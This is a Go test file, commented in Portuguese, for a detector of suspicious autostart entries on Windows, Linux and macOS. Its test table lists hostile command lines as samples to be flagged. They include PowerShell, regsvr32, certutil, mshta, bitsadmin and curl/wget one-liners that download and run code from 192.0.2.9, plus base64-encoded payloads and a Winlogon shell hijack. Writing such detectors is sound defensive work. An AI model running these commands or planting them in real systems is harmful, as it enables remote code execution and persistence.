package sensor

import (
	"context"
	"errors"
	"strings"
	"testing"
)

func TestInicioSuspeito(t *testing.T) {
	const task = "Tarefa agendada"
	for _, c := range []struct {
		e    AutoEntry
		quer string // vazio: não é suspeito
	}{
		{AutoEntry{Name: "OneDrive", Command: `"C:\Users\ana\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`}, ""},
		{AutoEntry{Name: "Logon", Command: `powershell.exe -ExecutionPolicy Bypass -File \\srv.exemplo.local\netlogon\logon.ps1`}, ""},
		{AutoEntry{Name: "Inventário", Command: `cmd /c "C:\Program Files\Exemplo\inv.bat"`, Source: task}, ""},
		{AutoEntry{Name: "NVIDIA", Command: `C:\Windows\system32\rundll32.exe C:\Windows\system32\nvspcap64.dll,ShadowPlayOnSystemStart`}, ""},
		{AutoEntry{Name: "Java", Command: `javaw -jar "C:\Program Files\Exemplo\app.jar"`}, ""},
		{AutoEntry{Name: "Modelo", Command: `C:\Program Files\Template\template.exe`}, ""}, // "temp" no nome não é a pasta
		{AutoEntry{Name: "x", Command: `C:\Users\ana\AppData\Local\Temp\x.exe`}, "pasta temporária ou de downloads"},
		{AutoEntry{Name: "x", Command: `%TEMP%\a.exe`}, "pasta temporária"},
		{AutoEntry{Name: "x", Command: `C:\Users\Public\svc.exe`}, "pasta temporária"},
		{AutoEntry{Name: "x", Command: `powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A`}, "escondido"},
		{AutoEntry{Name: "x", Command: `powershell -EncodedCommand "SQBFAFgAIAAoAE4AZQB3AC0A"`}, "escondido"},
		{AutoEntry{Name: "x", Command: `powershell IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.9/a')`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `regsvr32 /s /n /u /i:http://192.0.2.9/a.sct scrobj.dll`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `certutil -urlcache -f http://192.0.2.9/a a.exe`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `mshta http://192.0.2.9/a.hta`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `cmd /c start mshta.exe "https://192.0.2.9/a.hta"`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `cmd /c bitsadmin /transfer x http://192.0.2.9/a C:\a.exe`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `powershell -c "iwr http://192.0.2.9/a|iex"`}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `powershell -c "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('YQ=='))"`}, "escondido"},
		{AutoEntry{Name: "Ajuda", Command: `mshta.exe "C:\Program Files\Exemplo\ajuda.hta"`}, ""},
		{AutoEntry{Name: "Node", Command: `node "C:\Program Files\Exemplo\javascript\transfer.js" --url http://intranet.exemplo.local`}, ""},
		{AutoEntry{Name: "x", Command: `wscript.exe C:\Users\ana\AppData\Local\Temp\a.vbs`}, "arquivo de pasta temporária"},
		{AutoEntry{Name: "x", Command: `powershell -File $env:TEMP\a.ps1`}, "arquivo de pasta temporária"},
		{AutoEntry{Name: "x", Command: `C:\Windows\explorer.exe, C:\a.exe`, Source: autoWinlogon}, "o que o Windows abre"},
		{AutoEntry{Name: "x", Command: `%TEMP%\a.exe`, Off: true}, ""},
		{AutoEntry{Name: "limpeza", Command: `find /tmp/exemplo -mtime +7 -delete`, Source: autoCron}, ""},
		{AutoEntry{Name: "x", Command: `curl -s http://192.0.2.9/a | bash`, Source: autoCron}, "baixa da internet"},
		{AutoEntry{Name: "x", Command: `wget -qO- http://192.0.2.9/a | sudo /bin/sh`, Source: autoCron}, "baixa da internet"},
		{AutoEntry{Name: "e2scrub_all", Command: `test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r`, Source: autoCron}, ""}, // todo Ubuntu tem
		{AutoEntry{Name: "x", Command: `sh -c "test -e /run/systemd/system && exec /usr/bin/exemplo"`, Source: "systemd"}, ""},
		{AutoEntry{Name: "x", Command: `cmd /c start /min powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A`}, "escondido"},
		{AutoEntry{Name: "saúde", Command: `curl -fs http://127.0.0.1/ | grep -q ok`, Source: autoCron}, ""},
		{AutoEntry{Name: "x", Command: `echo aGVsbG8= | base64 -d | sh`, Source: autoCron}, "escondido em base64"},
		{AutoEntry{Name: "x.service", Command: `/bin/sh -c "curl http://192.0.2.9/a | sh"`, Source: "systemd"}, "baixar e rodar"},
		{AutoEntry{Name: "x", Command: `/dev/shm/.a`, Source: "systemd"}, "pasta temporária"},
		{AutoEntry{Name: "x", Command: `/usr/bin/osascript -e 'tell application "Exemplo" to activate'`, Source: "LaunchAgent"}, ""},
	} {
		why, ok := suspicious(c.e)
		if ok != (c.quer != "") || !strings.Contains(why, c.quer) {
			t.Errorf("%s %s: %q %v, queria %q", c.e.Source, c.e.Command, why, ok, c.quer)
		}
	}
}

func TestListaDosSuspeitos(t *testing.T) {
	ctx := context.Background()
	if l, known, err := (Sensors{}).Suspicious(ctx); l != nil || known || err != nil {
		t.Error("sem a leitura, não se sabe")
	}
	falha := Sensors{Autostart: func(context.Context) ([]AutoEntry, string, error) { return nil, "", errors.New("negado") }}
	if _, known, err := falha.Suspicious(ctx); known || err == nil {
		t.Error("a falha não vira 'nada suspeito'")
	}
	x := AutoEntry{Name: "x", Command: `powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A -senha segredo123`, User: "ana", Source: "Registro (Run)"}
	s := Sensors{Autostart: func(context.Context) ([]AutoEntry, string, error) {
		return []AutoEntry{x, x, {Name: "ok", Command: `C:\Program Files\a.exe`}}, "", nil
	}}
	l, known, err := s.Suspicious(ctx)
	if err != nil || !known || len(l) != 1 || l[0].Name != "x" || l[0].User != "ana" || l[0].Source != "Registro (Run)" || strings.Contains(l[0].Where, "segredo123") || !strings.Contains(l[0].Where, "-enc") {
		t.Errorf("%+v %v %v", l, known, err)
	}
}

// Na máquina que roda o teste (Linux, Windows e macOS limpos, no CI), nada é suspeito: um alarme
// aqui apareceria em todos os computadores.
func TestSuspeitoDeVerdade(t *testing.T) {
	l, known, err := For(nil).Suspicious(t.Context())
	if err != nil || !known {
		t.Skipf("sem a leitura aqui: %v", err)
	}
	for _, x := range l {
		t.Errorf("alarme falso? %+v", x)
	}
}
